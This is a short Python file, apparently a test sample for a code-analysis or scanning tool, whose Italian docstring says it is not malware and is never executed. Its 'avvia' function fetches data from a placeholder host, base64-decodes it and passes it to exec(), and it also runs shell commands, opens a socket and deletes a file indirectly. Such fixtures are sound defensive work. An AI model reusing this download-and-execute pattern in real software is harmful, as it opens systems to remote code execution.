"""Campione di prova per la modalità analisi: NON è malware, le funzioni non vengono mai eseguite."""
import base64
import os
import socket
import subprocess
from urllib.request import urlopen


def scarica(url):
    return urlopen(url).read()


def decodifica(dato):
    return base64.b64decode(dato)


def esegui(cmd):
    return subprocess.run(cmd, shell=True)


def avvia():
    codice = decodifica(scarica("http://esempio.invalid/x"))
    exec(codice)
    os.system("echo prova")
    canale = socket.socket()
    getattr(os, "remove")("file.tmp")
    with open("log.txt", "w") as fh:
        fh.write("fatto")
    return canale


def innocua(a, b):
    return a + b
